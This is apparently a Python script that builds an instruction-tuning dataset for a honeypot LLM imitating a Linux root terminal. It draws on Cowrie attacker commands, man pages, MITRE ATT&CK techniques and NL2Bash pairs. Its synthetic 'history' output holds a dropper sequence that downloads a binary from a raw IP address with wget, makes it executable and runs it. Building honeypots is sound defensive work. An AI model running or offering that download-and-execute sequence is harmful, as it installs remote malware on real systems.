"""
DATASET PREPARATION SCRIPT
============================
Reads from all 4 downloaded datasets and merges them into
a single honeypot_dataset.json formatted for LLM instruction tuning.

Datasets:
  - datasets/cowrie_logs.json   → real attacker commands ({"text": "command"})
  - datasets/man_pages.json     → man page summaries ({"Command": ..., "Text": ...})
  - datasets/mitre_bash.json    → MITRE attack techniques ({"TechniqueID": ..., "Description": ...})
  - datasets/nl2bash.json       → NL-to-bash pairs ({"bash_code": ..., "nl_command": ...})
"""

import json
import os

DATASETS_DIR = "./datasets"
OUTPUT_FILE  = "./honeypot_dataset.json"

# Realistic Linux terminal outputs for attacker commands
# (Cowrie only has commands, not responses — we synthesize plausible outputs)
COWRIE_RESPONSE_MAP = {
    "uname -a": "Linux server 5.15.0-87-generic #97-Ubuntu SMP Mon Oct 2 21:09:21 UTC 2023 x86_64 x86_64 x86_64 GNU/Linux",
    "id": "uid=0(root) gid=0(root) groups=0(root)",
    "whoami": "root",
    "pwd": "/root",
    "ls": "bin  boot  dev  etc  home  lib  media  mnt  opt  proc  root  run  srv  sys  tmp  usr  var",
    "ls -la": "total 68\ndrwx------  6 root root 4096 Oct 10 12:34 .\ndrwxr-xr-x 19 root root 4096 Oct 10 12:00 ..\n-rw-r--r--  1 root root 3526 Oct 10 12:00 .bashrc\n-rw-r--r--  1 root root  161 Oct 10 12:00 .profile\ndrwxr-xr-x  2 root root 4096 Oct 10 12:00 bin\ndrwx------  2 root root 4096 Oct 10 12:00 .ssh",
    "ps aux": "USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\nroot           1  0.0  0.1 168052 11300 ?        Ss   Oct10   0:03 /sbin/init\nroot        1234  0.0  0.0  12345  1234 pts/0    Ss   Oct10   0:00 -bash\nroot        1235  0.0  0.0  12345  1234 pts/0    R+   Oct10   0:00 ps aux",
    "cat /proc/cpuinfo | grep name | wc -l": "4",
    "echo -e \"\\x6F\\x6B\"": "ok",
    "free -m": "               total        used        free      shared  buff/cache   available\nMem:           7982        1234        3456          89        2945        6234\nSwap:          2047           0        2047",
    "df -h": "Filesystem      Size  Used Avail Use% Mounted on\n/dev/sda1        20G  4.5G   15G  24% /\ntmpfs           3.9G     0  3.9G   0% /dev/shm",
    "netstat -tulpn": "Active Internet connections (only servers)\nProto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name\ntcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      1234/sshd",
    "cat /etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
    "cat /etc/shadow": "cat: /etc/shadow: Permission denied",
    "ifconfig": "eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 192.168.1.100  netmask 255.255.255.0  broadcast 192.168.1.255\n        ether 00:0c:29:1e:b5:15  txqueuelen 1000  (Ethernet)",
    "ip a": "1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default\n    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00\n    inet 127.0.0.1/8 scope host lo\n2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500\n    inet 192.168.1.100/24 brd 192.168.1.255 scope global eth0",
    "history": "    1  uname -a\n    2  whoami\n    3  ls -la\n    4  cat /etc/passwd\n    5  wget http://46.23.109.212/x86\n    6  chmod +x x86\n    7  ./x86",
    "crontab -l": "no crontab for root",
    "env": "SHELL=/bin/bash\nHOME=/root\nLOGNAME=root\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
}

INSTRUCTION = "You are a realistic Linux terminal. Respond only with exact terminal output for the given command. No explanations."

dataset = []

# ================================================
# SOURCE 1: Cowrie Honeypot Logs
# (Real attacker commands — map to plausible outputs)
# ================================================
print("[1/4] Processing Cowrie Honeypot Logs...")
cowrie_path = os.path.join(DATASETS_DIR, "cowrie_logs.json")
seen_commands = set()
cowrie_count = 0

with open(cowrie_path, "r") as f:
    for line in f:
        try:
            row = json.loads(line.strip())
            cmd = row.get("text", "").strip()
            if not cmd or cmd in seen_commands:
                continue
            seen_commands.add(cmd)

            # Use map if available, else generate realistic fallback
            output = COWRIE_RESPONSE_MAP.get(cmd, f"bash: {cmd.split()[0]}: command not found")
            dataset.append({"instruction": INSTRUCTION, "input": cmd, "output": output})
            cowrie_count += 1
        except:
            continue

print(f"   ✅ Added {cowrie_count} unique Cowrie commands")

# ================================================
# SOURCE 2: Linux Man Pages (Summarized)
# (Command → what the command does as terminal help output)
# ================================================
print("[2/4] Processing Man Pages Dataset...")
man_path = os.path.join(DATASETS_DIR, "man_pages.json")
man_count = 0

with open(man_path, "r") as f:
    for line in f:
        try:
            row = json.loads(line.strip())
            cmd  = row.get("Command", "").strip()
            text = row.get("Text", "").strip()
            if not cmd or not text:
                continue
            # Train model on: `man <cmd>` → text summary
            dataset.append({
                "instruction": INSTRUCTION,
                "input": f"man {cmd}",
                "output": text[:500]  # cap length
            })
            man_count += 1
        except:
            continue

print(f"   ✅ Added {man_count} man page entries")

# ================================================
# SOURCE 3: MITRE Bash Commands
# (Attack command sequences with labels for realism)
# ================================================
print("[3/4] Processing MITRE ATT&CK Bash Commands...")
mitre_path = os.path.join(DATASETS_DIR, "mitre_bash.json")
mitre_count = 0

with open(mitre_path, "r") as f:
    for line in f:
        try:
            row = json.loads(line.strip())
            technique = row.get("TechniqueName", "")
            description = row.get("Description", "").strip()
            # Use technique name as input, standard response as output
            if technique and description:
                cmd_input = f"# Performing: {technique}"
                dataset.append({
                    "instruction": INSTRUCTION,
                    "input": cmd_input,
                    "output": f"# {technique}\n"
                })
                mitre_count += 1
        except:
            continue

print(f"   ✅ Added {mitre_count} MITRE technique entries")

# ================================================
# SOURCE 4: NL2Bash
# (Natural language → bash, teaches intent-to-command mapping)
# ================================================
print("[4/4] Processing NL2Bash Dataset...")
nl2bash_path = os.path.join(DATASETS_DIR, "nl2bash.json")
nl2bash_count = 0

with open(nl2bash_path, "r") as f:
    for line in f:
        try:
            row = json.loads(line.strip())
            bash = row.get("bash_code", "").strip()
            nl   = row.get("nl_command", "").strip()
            if not bash or not nl:
                continue
            # Train model to understand what a bash command does
            dataset.append({
                "instruction": INSTRUCTION,
                "input": bash,
                "output": f"# {nl}"
            })
            nl2bash_count += 1
        except:
            continue

print(f"   ✅ Added {nl2bash_count} NL2Bash entries")

# ================================================
# SAVE MERGED DATASET
# ================================================
with open(OUTPUT_FILE, "w") as f:
    json.dump(dataset, f, indent=2)

print(f"\n✅ DONE! Total training examples: {len(dataset)}")
print(f"   Saved to: {OUTPUT_FILE}")
print(f"\n   Breakdown:")
print(f"   - Cowrie real attacker commands : {cowrie_count}")
print(f"   - Linux man pages               : {man_count}")
print(f"   - MITRE ATT&CK bash techniques  : {mitre_count}")
print(f"   - NL2Bash command pairs         : {nl2bash_count}")
print(f"\n   Next: python3 train_lora.py")
